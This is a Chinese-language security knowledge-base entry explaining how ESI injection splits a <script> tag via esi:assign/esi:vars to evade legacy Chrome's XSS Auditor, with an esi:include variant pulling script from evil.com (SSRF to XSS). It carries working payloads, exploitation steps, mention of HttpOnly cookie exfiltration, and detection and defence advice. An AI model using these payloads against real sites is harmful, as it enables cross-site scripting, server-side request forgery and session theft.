---
id: web-generic-xss-esi-assign-vars-tag-split-xssauditor-bypass
title: ESI 注入绕过 Chrome XSS 过滤器：esi:assign 暂存 'cript' + esi:vars 服务端拼回 <script> 标签，URL 碎片与响应 token 失配不被 XSS Auditor 拦截（变体：esi:include 外域 poc.html 的 SSRF→XSS）
type: scenario
domain: web
path: web/generic/xss
technique: esi-assign-vars-script-tag-split-xssauditor-bypass
tags:
- web
- xss
- filter-bypass
- chrome
- xss-auditor
- esi
- edge-side-include
- reflected-xss
- legacy-browser
- esi-assign
- esi-vars
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1322
  verified_at: '2026-12-16T14:09:08+08:00'
  notes: 已对照原文核对：esi:assign(var1='cript')+esi:vars 拆分 <script> 绕过 Chrome XSS Auditor 的 payload、服务端展开结果、Chromium 65.0.3325.146 弹窗截图及 esi:include 外域 poc.html 的 SSRF→XSS 变体均与原文一致；原文未给受影响版本、无 CVE，未设 affected_versions。未验证点：未实机复现，具体 ESI 产品环境原文未说明。
url: /docs/web/generic/xss/web-generic-xss-esi-assign-vars-tag-split-xssauditor-bypass/
draft: false
kb_aliases:
- ESI 注入 XSS
- esi:assign esi:vars 绕过 XSS 过滤器
- ESI 标签拆分绕过 Chrome XSS Auditor
- XSS Auditor bypass ESI
- Edge Side Include 注入 XSS
- esi:include SSRF XSS
- ESI 引擎服务端重组 script 标签
---

## 一句话结论

当反射用户输入的响应经过启用 ESI 的边缘代理/缓存时，攻击者可把 `<script>` 标签拆成 ESI 变量与 `<esi:vars>` 碎片：用 `<esi:assign name="var1" value="'cript'"/>` 把 `cript` 存进 ESI 变量，再写 `<s<esi:vars name="$(var1)"/>>alert(...);</s<esi:vars name="$(var1)"/>>`，服务端 ESI 引擎展开后拼回完整 `<script>...</script>`；URL 参数里是 ESI 标签碎片而非 `<script>`，旧版 Chrome 的 XSS Auditor 把响应中的危险 token 与请求 URL 原文比对时找不到一致片段（客户端无法处理、也不识别 ESI 标签），反射型 XSS 因此不被拦截。若引擎不支持 vars，可改用 `<esi:include src="http://evil.com/poc.html"/>` 让代理经 SSRF 取回外域含 `<script>` 的页面嵌入响应，实现 SSRF→XSS。

## 原理

- **ESI 注入根因**：ESI（Edge Side Include）是基于 XML 标签的标记语言，HTTP 中间件（反向代理、负载均衡、缓存服务器、代理服务器）在把上游响应交给客户端前解析并执行其中的 ESI 标签。中间件不能正确识别 ESI 标签来自上游服务器还是恶意用户——攻击者把 `<esi:...>` 注入进会被代理解析的响应，代理就按“来自上游服务器的模板”盲目解析并转发。
- **ESI 解析器只认原始 `<` 和 `>`**：它不做实体解码，只解析原始字符。因此应用把用户输入原样反射（未转义 `<` `>`）且响应经过 ESI 代理时即具备注入条件；若应用做了 HTML 实体编码则标签不会被解析。ESI 标签也不必注入在 HTML 上下文：JSON 对象、CSV 等载体（框架默认会转义 HTML 字符，却常被开发者用来给缓存/静态页塞动态参数）同样能承载原始 ESI 标签。
- **Chrome XSS Auditor 的比对模型**：旧版 Chrome 的客户端 XSS 过滤器把用户输入与页面响应做比较——响应中出现能启发式识别为 HTML/JS 的反射内容就实施拦截。
- **为什么 ESI 能绕过 Auditor**：ESI 标签在客户端无法处理，Auditor 不认识 ESI 语法。攻击者把 payload 交给 ESI 引擎处理：URL 里提交的是 `<esi:assign .../>` 与 `<s<esi:vars .../>` 这类碎片，浏览器收到的响应却是 ESI 引擎先在服务端展开重组后的 `<script>alert(...)</script>`——响应里的危险 token 在 URL 原文中找不到同样的文本，Auditor 的反射比对失配而放行；在浏览器处理 JS 之前，ESI 引擎已把完整 payload 构造好。
- **变量机制**：`<esi:assign name="var1" value="'cript'"/>` 给 ESI 变量赋值，`$(变量名)` 在输出位置展开其值。本例 var1 值为 `cript`：`<s` + 展开的 `cript` + `>` 组成 `<script>`，`</s` + `cript` + `>` 组成 `</script>`。`<s<esi:vars name="$(var1)"/>` 与其后 `>` 之间的换行按 HTML 规则算标签内空白，不影响 `<script\n>` 成立。
- **能力边界**：并非所有 ESI 产品都支持自定义 ESI 变量（需 vars 支持，如 Squid3、Akamai ETS、Node.js' esi；Varnish、Fastly 等不支持）。不支持 vars 时可改用 includes：`<esi:include src="http://evil.com/poc.html"/>` 让代理发侧向 HTTP 请求取回攻击者页面，页面里的 `<script>alert(1)</script>` 被拼进响应形成 DOM 型 XSS（该请求由中间件服务器发出，同时是一次 SSRF）。
- **浏览器前提**：XSS Auditor 只存在于旧版 Chrome（约 Chrome 4~78，Chrome 78 已移除）；现代浏览器没有该过滤器。ESI 注入本身的危害不依赖 Auditor，本绕过只对仍开启 Auditor 的旧 Chrome/内嵌 Chromium 有意义。

## 触发条件

- 目标响应链路经过启用 ESI 的边缘代理/缓存/负载均衡（Varnish、Squid、Fastly、Akamai、F5、LiteSpeed、Node.js esi、IBM WebSphere、Oracle WebLogic 等；需产品实际开启 ESI 解析）。
- 上游应用把用户可控输入原样反射进会被该代理解析的响应（参数、JSON/CSV 载体均可），未做 HTML 实体编码（ESI 解析器只解析原始 `<` `>`）。
- 拆分 script 的 payload 要求 ESI 引擎支持 `esi:assign` + `esi:vars`（vars 能力）；只支持 includes 的引擎改走 SSRF→XSS 变体，且攻击者外域可达。
- 受害者浏览器为仍启用 XSS Auditor 的旧版 Chrome（约 4~78，默认开启或 `X-XSS-Protection: 1`）。
- include 变体需攻击者能托管外域 HTML 页面；判定 ESI 是否被解析需能观测回连。

## 利用步骤

1. **确认 ESI 处理**：看响应头/代理指纹（缓存代理特征头等），或在参数里放 `<esi:include src="http://attacker/ping"/>` 观察代理是否发来回连。
2. **找反射点**：寻找用户输入被原样回显在经代理解析的响应里的位置（GET/POST 参数、路径、JSON 字段、CSV 字段等）。
3. **构造拆分 payload（vars 引擎）**：在 URL 参数 `x=` 中放入 `<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>>alert(...);</s<esi:vars name="$(var1)"/>>`，按 URL 编码提交。
4. **验证**：服务端 ESI 引擎处理后响应变为 `<script>alert(...);</script>`；旧 Chrome 中 XSS Auditor 不拦截（响应 token 在 URL 中无匹配），弹窗执行。实验环境 Chromium 65.0.3325.146 (Developer Build) 弹窗内容为 `/Chrome XSS filter bypass/`。
5. **替代路径（仅 includes 引擎）**：外域放 `poc.html`（内含 `<script>alert(1)</script>`），注入 `GET /index.php?msg=<esi:include src="http://evil.com/poc.html" />`；代理取回 poc.html 并把内容反射进页面 → 执行外域脚本（SSRF→XSS）。
6. **扩大危害**：把 alert 换成任意 XSS 载荷（在目标源上下文执行，可带出页面数据、发起请求或组合 CSRF）。

## PoC

```text
# 拆分 script 标签绕 Chrome XSS Auditor（需 ESI 引擎支持 esi:assign/esi:vars）
x=<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>
>alert(/Chrome%20XSS%20filter%20bypass/);</s<esi:vars name="$(var1)"/>>

# ESI 引擎在服务端展开后实际返回给浏览器的响应
<script>alert(/Chrome%20XSS%20filter%20bypass/);</script>
```

```text
# SSRF→XSS 变体（引擎不支持 vars、支持 includes）
# 攻击者外域 poc.html:
<script>alert(1)</script>

# 注入请求:
GET /index.php?msg=<esi:include src="http://evil.com/poc.html" />
```

说明：未给出具体 ESI 产品环境；vars 拆分路径需引擎支持 esi:assign/esi:vars，换其他引擎可能不解析。

## 变体与关联

- **同根因的其它利用**：ESI 标签还可做纯 SSRF（`<esi:include src="http://evil.com/"/>`）和借 `$(HTTP_COOKIE{'JSESSIONID'})` 变量绕过 HttpOnly 外带 Cookie，见 [[web-generic-ssrf-esi-include-vars-cookie-exfil-proxy-matrix]]（含产品能力矩阵、Varnish 首字节约束、`ESI_DISABLE_XML_CHECK` 等）。
- **XSSAuditor 失配绕过家族**：[[web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass]]（输出端实体编码造成响应与 URL 不一致）、[[web-generic-xss-chrome-xss-auditor-cdn-http-https-upgrade-mismatch]]（CDN 把 http 升级 https 并补引号造成失配）。本卡的区别是失配由「ESI 引擎服务端重组 payload」制造：URL 里是 ESI 碎片，响应里是完整 `<script>`。
- **引擎差异**：支持 vars 才有拆分 script 的路径；只支持 include 的（Varnish/Fastly/nodesi）只能走外域 include 的 SSRF→XSS；要求上游响应才执行 ESI 的产品（Squid3、Varnish）需把 payload 放进上游响应（即反射点）。
- **载体变体**：反射参数、JSON 字段、CSV 字段等，只要求原始 `<` `>` 未被转义。
- **边界**：目标无 ESI 代理、输入已 HTML 编码则不成立；Chrome 78 起 XSS Auditor 已移除，仅旧版 Chrome 有意义。

## 检测与防御

- **检测**：请求参数/响应体中出现 `<esi:`、`esi:assign`、`esi:vars`、`esi:include`、`$(` 变量语法等特征；代理日志中出现由 ESI 子请求产生的异常外连；反射内容含未转义原始 `<` `>`。
- **防御**：对用户输入做 HTML 实体编码（把 `<` 编码为 `&lt;` 等，ESI 解析器即无法解析标签）；不需要 ESI 的代理关闭 ESI；代理侧对 ESI 标签做白名单或转义响应体；ESI 引擎关闭 vars 能力、对 include 配主机白名单。
- **浏览器侧**：旧 Chrome 的 XSS Auditor 不能作为唯一防线（新 Chrome 已移除，且它只是反射比对，不判断语义）；根治靠输入净化与代理侧 ESI 管控。
